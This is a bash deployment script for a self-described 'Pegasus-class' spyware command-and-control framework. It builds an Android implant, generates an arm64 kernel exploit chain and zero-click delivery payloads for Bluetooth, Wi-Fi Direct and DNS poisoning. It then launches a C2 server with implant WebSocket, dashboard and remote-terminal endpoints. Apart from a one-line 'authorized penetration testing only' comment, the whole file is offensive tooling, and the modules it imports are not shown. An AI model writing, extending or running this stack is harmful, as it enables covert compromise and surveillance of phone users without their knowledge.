#!/bin/bash
# setup.sh — Full Pegasus-class stack deployment
# Authorized penetration testing only

set -e

echo "[*] Pegasus-Class C2 Framework - Deployment"
echo "[*] ========================================="

# Create directory structure
mkdir -p core delivery web payloads logs database certs

# Generate self-signed certs and exploit chain
echo "[*] Generating TLS certificates and exploit chain..."
python3 c2_server.py --generate-exploit-chain

# Generate the Android implant (requires Android SDK)
if command -v gradle &> /dev/null && [ -d "android_implant" ]; then
    echo "[*] Building Android implant APK..."
    cd android_implant/
    gradle assembleRelease --quiet
    cp app/build/outputs/apk/release/app-release.apk ../payloads/implant.apk
    cd ..
    echo "[+] Implant APK: payloads/implant.apk ($(wc -c < payloads/implant.apk) bytes)"
else
    echo "[!] Generating small native implant fallback..."
    python3 c2_server.py --generate-small-implant || true
    if [ -f "implant.bin" ]; then
        mv implant.bin payloads/implant.apk
    fi
    echo "[+] Small native implant fallback generated as: payloads/implant.apk"
fi

# Generate exploit chain binary
echo "[*] Generating kernel exploit chain binary..."
python3 -c "
from c2_server import KernelExploitInjector
ke = KernelExploitInjector('arm64')
chain = ke.generate_full_chain_payload()
with open('payloads/exploit_chain.bin', 'wb') as f:
    f.write(chain)
print(f'[+] Chain payload: {len(chain)} bytes')
"

# Package for delivery
echo "[*] Preparing zero-click delivery payloads..."
python3 -c "
from delivery.zero_click_delivery import ZeroClickDelivery
import os

# Bluetooth payload
bt = ZeroClickDelivery.generate_bluetooth_exploit_payload('00:11:22:33:44:55')
with open('payloads/bluetooth_payload.bin', 'wb') as f:
    f.write(bt)

# Wi-Fi payload
wifi = ZeroClickDelivery.generate_wifi_direct_exploit()
with open('payloads/wifi_payload.bin', 'wb') as f:
    f.write(wifi)

# DNS payload
from delivery.zero_click_delivery import DNSPoisonTrigger
dns = DNSPoisonTrigger('127.0.0.1')
dns_payload = dns.generate_dns_exploit_payload()
with open('payloads/dns_payload.bin', 'wb') as f:
    f.write(dns_payload)

# If implant exists, package for delivery
if os.path.exists('payloads/implant.apk'):
    payload = ZeroClickDelivery.prepare_implant_for_delivery('payloads/implant.apk')
    with open('payloads/implant_payload.bin', 'wb') as f:
        f.write(payload)

print('[+] Delivery payloads ready in ./payloads/')
"

# Start C2
echo "[*] Starting C2 server..."
echo "[*] WSS Implant: wss://YOUR_SERVER:8443/ws"
echo "[*] Dashboard:   http://YOUR_SERVER:8080"
echo "[*] Terminal:    http://YOUR_SERVER:8080/terminal"
echo "[*] Encryption key saved to database/implant_key.bin"
echo ""

# Start the server
exec python3 c2_server.py
